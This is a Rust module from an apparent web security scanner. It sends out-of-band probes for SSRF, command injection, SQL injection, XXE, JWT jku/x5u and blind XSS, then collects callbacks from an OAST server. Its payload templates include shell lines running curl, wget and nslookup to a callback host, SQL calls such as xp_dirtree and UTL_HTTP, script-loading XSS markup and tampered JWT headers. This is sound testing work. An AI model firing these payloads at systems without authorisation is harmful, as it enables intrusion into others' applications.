//! Out-of-band checks (WP-59). A probe puts a host from the scan's OAST session (a Lookout server) in an insertion
//! point; if the application fetches or resolves it, even long after it answered, the server records it. The check
//! only sends the probes and remembers which probe went where: after the units have run, [`collect`] polls the server
//! for a while and reports the probes that were called back. A callback names its probe by the tag in front of the
//! session token, so a callback proves only the probe that carried that tag.

use std::collections::HashMap;
use std::sync::Arc;
use std::time::{Duration, Instant};

use bosun_oast::{Hit, Protocol, Session};

use crate::{Confidence, Finding, Point, Req, Severity, Shared, Strength};

pub const SSRF_OAST: &str = "active-ssrf-oast";
pub const CMDI_OAST: &str = "active-cmdi-oast";
pub const SQLI_OAST: &str = "active-sqli-oast";
pub const XXE_OAST: &str = "active-xxe-oast";
/// A JWT whose `jku` and `x5u` headers name the OAST host: a server that fetches the key set a token points at
/// calls out before it checks anything.
pub const JWT_JKU_OAST: &str = "active-jwt-jku-oast";
/// Stores markup that loads a script from the OAST server when a reviewer's browser renders it: it saves data in
/// the application, so it is off unless named.
pub const XSS_BLIND: &str = "active-xss-blind";

/// The checks that need an OAST session.
pub const OAST_CHECKS: &[&str] = &[SSRF_OAST, CMDI_OAST, SQLI_OAST, XXE_OAST, JWT_JKU_OAST, XSS_BLIND];

pub fn is_oast_check(id: &str) -> bool {
    OAST_CHECKS.contains(&id)
}

/// How a callback to each check's probe is reported.
struct Kind {
    title: &'static str,
    title_dns: &'static str,
    severity: Severity,
    /// What an HTTP callback proves; a name lookup alone is always firm.
    http_confidence: Confidence,
    remediation: &'static str,
    cwe: u32,
}

fn kind(check: &str) -> Kind {
    match check {
        CMDI_OAST => Kind {
            title: "OS command injection (out-of-band)",
            title_dns: "OS command injection, name lookup only (out-of-band)",
            severity: Severity::High,
            http_confidence: Confidence::Certain,
            remediation: "Never build shell commands from request data; call the program directly with an argument list and validate the value.",
            cwe: 78,
        },
        SQLI_OAST => Kind {
            title: "SQL injection (out-of-band)",
            title_dns: "SQL injection, name lookup only (out-of-band)",
            severity: Severity::High,
            http_confidence: Confidence::Certain,
            remediation: "Use parameterised queries, and take the database account's network and file access away.",
            cwe: 89,
        },
        XXE_OAST => Kind {
            title: "XML external entity injection (out-of-band)",
            title_dns: "XML external entity injection, name lookup only (out-of-band)",
            severity: Severity::High,
            http_confidence: Confidence::Certain,
            remediation: "Turn off DTDs, external entities and XInclude in the XML parser.",
            cwe: 611,
        },
        JWT_JKU_OAST => Kind {
            title: "JWT key set fetched from the token's own header (jku/x5u, out-of-band)",
            title_dns: "JWT key set host looked up from the token's own header (jku/x5u, out-of-band)",
            severity: Severity::High,
            http_confidence: Confidence::Certain,
            remediation: "Ignore the `jku` and `x5u` headers, or fetch them only from a short list of hosts you trust; verify with keys the server was configured with.",
            cwe: 918,
        },
        XSS_BLIND => Kind {
            title: "Blind cross-site scripting (out-of-band)",
            title_dns: "Blind cross-site scripting, name lookup only (out-of-band)",
            severity: Severity::High,
            // Something rendered the stored markup and loaded the script, but a mail preview or a crawler can
            // fetch a `src` without running it.
            http_confidence: Confidence::Firm,
            remediation: "Escape stored data where it is shown, in every view that shows it, including admin and support tools; send a Content-Security-Policy.",
            cwe: 79,
        },
        _ => Kind {
            title: "Server-side request forgery (out-of-band)",
            title_dns: "Server-side name lookup of an injected host (out-of-band)",
            severity: Severity::High,
            http_confidence: Confidence::Certain,
            remediation: "Do not fetch URLs taken from requests; if you must, resolve the name yourself, refuse internal addresses, and allow only listed hosts.",
            cwe: 918,
        },
    }
}

/// The OAST session a scan uses and how long it waits for callbacks once the probes are sent.
#[derive(Clone)]
pub struct OastOptions {
    pub client: Arc<dyn Session>,
    pub wait: Duration,
}

impl std::fmt::Debug for OastOptions {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("OastOptions")
            .field("client", &self.client)
            .field("wait", &self.wait)
            .finish()
    }
}

/// A probe that was sent and may still be called back.
pub(crate) struct Pending {
    check: &'static str,
    url: String,
    point: String,
    payload: String,
    flow_id: i64,
}

/// Names that suggest the value is fetched by the server; at low strength only these points are probed.
fn urlish(name: &str) -> bool {
    const HINTS: &[&str] = &[
        "url", "uri", "src", "href", "link", "redirect", "next", "dest", "callback", "host", "feed", "image",
        "img", "proxy", "target", "site", "domain", "webhook", "fetch", "load", "return",
    ];
    let n = name.to_ascii_lowercase();
    HINTS.iter().any(|h| n.contains(h))
}

pub(crate) async fn ssrf(sh: &Shared, req: &Req, point: &Point) {
    let Some(o) = &sh.opts.oast else { return };
    let label = req.label(point);
    let name = label.split_once(':').map_or(label.as_str(), |(_, n)| n);
    let value = req.value(point);
    if sh.opts.strength == Strength::Low && !urlish(name) && !value.starts_with("http") {
        return;
    }
    let probe = o.client.payload(&sh.marker());
    let payload = probe.http_url();
    let raw = req.bytes(Some((point, &payload)));
    fire(sh, req, SSRF_OAST, probe.tag, label, payload, raw).await;
}

/// Send one probe and remember which tag went where.
async fn fire(
    sh: &Shared,
    req: &Req,
    check: &'static str,
    tag: String,
    point: String,
    payload: String,
    raw: Vec<u8>,
) {
    let Some(a) = sh.send(req, raw).await else {
        return;
    };
    if let Some(o) = &sh.opts.oast {
        o.client.note(&tag, a.flow_id, &format!("{check}: {point}")).await;
    }
    sh.pending
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .insert(
            tag,
            Pending {
                check,
                url: req.base_url(),
                point,
                payload,
                flow_id: a.flow_id,
            },
        );
}

/// Commands that make the host call out, in the forms a shell, a pipeline or a substitution would run.
pub(crate) async fn cmdi(sh: &Shared, req: &Req, point: &Point) {
    let Some(o) = &sh.opts.oast else { return };
    let orig = req.value(point);
    let mut shapes: Vec<&str> = vec![";curl http://{H}/;", "$(curl http://{H}/)"];
    if sh.opts.strength != Strength::Low {
        shapes.extend([
            "|curl http://{H}/",
            "`curl http://{H}/`",
            "&&curl http://{H}/",
            ";nslookup {H};",
        ]);
    }
    if sh.opts.strength == Strength::High {
        shapes.extend(["&nslookup {H}&", "|wget -q -O- http://{H}/"]);
    }
    for shape in shapes {
        let probe = o.client.payload(&sh.marker());
        let payload = format!("{orig}{}", shape.replace("{H}", &probe.host));
        let raw = req.bytes(Some((point, &payload)));
        fire(sh, req, CMDI_OAST, probe.tag, req.label(point), payload, raw).await;
    }
}

/// Statements that make the database call out: a share lookup, an HTTP request or a connection to a host.
pub(crate) async fn sqli(sh: &Shared, req: &Req, point: &Point) {
    let Some(o) = &sh.opts.oast else { return };
    let orig = req.value(point);
    let mut shapes: Vec<&str> = vec![
        "';exec master..xp_dirtree '//{H}/a'--",
        "'||(select UTL_HTTP.REQUEST('http://{H}/') from dual)||'",
    ];
    if sh.opts.strength != Strength::Low {
        shapes.extend([
            "' and load_file('\\\\{H}\\a')-- -",
            "';select dblink_connect('host={H} user=a dbname=a')--",
            ";exec master..xp_dirtree '//{H}/a'--",
        ]);
    }
    for shape in shapes {
        let probe = o.client.payload(&sh.marker());
        let payload = format!("{orig}{}", shape.replace("{H}", &probe.host));
        let raw = req.bytes(Some((point, &payload)));
        fire(sh, req, SQLI_OAST, probe.tag, req.label(point), payload, raw).await;
    }
}

/// Markup that loads a script from the OAST host once something renders it; the application may show it to
/// somebody else long after the answer.
pub(crate) async fn blind_xss(sh: &Shared, req: &Req, point: &Point) {
    let Some(o) = &sh.opts.oast else { return };
    let mut shapes: Vec<&str> = vec!["\"><script src=//{H}/x.js></script>"];
    if sh.opts.strength != Strength::Low {
        shapes.extend([
            "'><script src=//{H}/x.js></script>",
            "<script src=//{H}/x.js></script>",
        ]);
    }
    for shape in shapes {
        let probe = o.client.payload(&sh.marker());
        let payload = shape.replace("{H}", &probe.host);
        let raw = req.bytes(Some((point, &payload)));
        fire(sh, req, XSS_BLIND, probe.tag, req.label(point), payload, raw).await;
    }
}

/// An XML body with an external entity (and, above low strength, a parameter entity) that points at the OAST host.
pub(crate) async fn xxe(sh: &Shared, req: &Req) {
    let Some(o) = &sh.opts.oast else { return };
    let ct = req.content_type();
    if !ct.to_ascii_lowercase().contains("xml") {
        return;
    }
    let Some(body) = req.body_text() else { return };
    type Build = fn(&str, &str) -> Option<String>;
    let mut shapes: Vec<(&str, Build)> = vec![("xxe:oast-entity", crate::extra::with_entity)];
    if sh.opts.strength != Strength::Low {
        shapes.push(("xxe:oast-parameter-entity", crate::extra::with_parameter_entity));
    }
    for (point, build) in shapes {
        let probe = o.client.payload(&sh.marker());
        let Some(doc) = build(&body, &probe.http_url()) else {
            return;
        };
        let r = req.with_body(req.method(), &ct, &doc);
        let raw = r.bytes(None);
        fire(sh, &r, XXE_OAST, probe.tag, point.into(), doc, raw).await;
    }
}

/// Tokens the request carries, each sent again with its `jku` and `x5u` headers pointing at the OAST host (the
/// original signature kept, so nothing is forged that a server could accept without fetching the key).
pub(crate) async fn jwt_jku(sh: &Shared, req: &Req) {
    use base64::Engine as _;
    use base64::engine::general_purpose::URL_SAFE_NO_PAD as B64;
    let Some(o) = &sh.opts.oast else { return };
    let raw = req.bytes(None);
    for tok in crate::extra::tokens(&raw) {
        let parts: Vec<&str> = tok.split('.').collect();
        let [h, p, s] = parts[..] else { continue };
        let Some(mut head) = B64
            .decode(h)
            .ok()
            .and_then(|b| serde_json::from_slice::<serde_json::Value>(&b).ok())
            .filter(serde_json::Value::is_object)
        else {
            continue;
        };
        let names: &[&str] = if sh.opts.strength == Strength::Low {
            &["jku"]
        } else {
            &["jku", "x5u"]
        };
        for name in names {
            let probe = o.client.payload(&sh.marker());
            let url = probe.http_url();
            head[*name] = serde_json::Value::String(url.clone());
            let forged = format!("{}.{p}.{s}", B64.encode(head.to_string()));
            head.as_object_mut().map(|m| m.remove(*name));
            let bytes = crate::extra::replace(&raw, &tok, &forged);
            fire(
                sh,
                req,
                JWT_JKU_OAST,
                probe.tag,
                format!("jwt:{name}"),
                url,
                bytes,
            )
            .await;
        }
    }
}

/// Poll for callbacks until every probe has had an HTTP callback, the wait is over or the scan is stopped; report
/// the probes that were called back. Returns why polling failed, if it did.
pub(crate) async fn collect(sh: &Shared) -> Option<String> {
    let o = sh.opts.oast.as_ref()?;
    if sh
        .pending
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .is_empty()
    {
        return None;
    }
    let deadline = Instant::now() + o.wait;
    let mut seen: HashMap<String, Hit> = HashMap::new();
    let mut error = None;
    loop {
        match o.client.poll(sh.engine.gate()).await {
            Ok(hits) => {
                let pending = sh
                    .pending
                    .lock()
                    .unwrap_or_else(std::sync::PoisonError::into_inner);
                for h in hits {
                    let Some(tag) = h.tag.clone().filter(|t| pending.contains_key(t)) else {
                        continue;
                    };
                    // Keep the strongest evidence: an HTTP request over a name lookup.
                    let better = seen
                        .get(&tag)
                        .is_none_or(|old| old.protocol != Protocol::Http && h.protocol == Protocol::Http);
                    if better {
                        seen.insert(tag, h);
                    }
                }
                let all = pending
                    .keys()
                    .all(|t| seen.get(t).is_some_and(|h| h.protocol == Protocol::Http));
                if all {
                    break;
                }
            }
            Err(e) => {
                error = Some(e.to_string());
                break;
            }
        }
        if Instant::now() >= deadline || sh.ctl.is_stopped() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(250)).await;
    }
    let pending = sh
        .pending
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let mut tags: Vec<&String> = seen.keys().collect();
    tags.sort();
    for tag in tags {
        let (Some(p), Some(h)) = (pending.get(tag), seen.get(tag)) else {
            continue;
        };
        let http = h.protocol == Protocol::Http;
        let k = kind(p.check);
        sh.report(Finding {
            check: p.check.into(),
            title: if http { k.title } else { k.title_dns }.into(),
            severity: if http { k.severity } else { Severity::Medium },
            // A request proves the call; a bare name lookup may come from a resolver or a filter on the way,
            // so it is a firm finding at most.
            confidence: if http { k.http_confidence } else { Confidence::Firm },
            url: p.url.clone(),
            point: p.point.clone(),
            payload: p.payload.clone(),
            detail: format!(
                "The host {} sent in {} was {} by {} ({}); nothing else could have sent that name.",
                h.name,
                p.point,
                if http { "requested" } else { "looked up" },
                h.remote,
                h.summary
            ),
            remediation: k.remediation.into(),
            cwe: vec![k.cwe],
            flow_id: p.flow_id,
        });
    }
    error
}
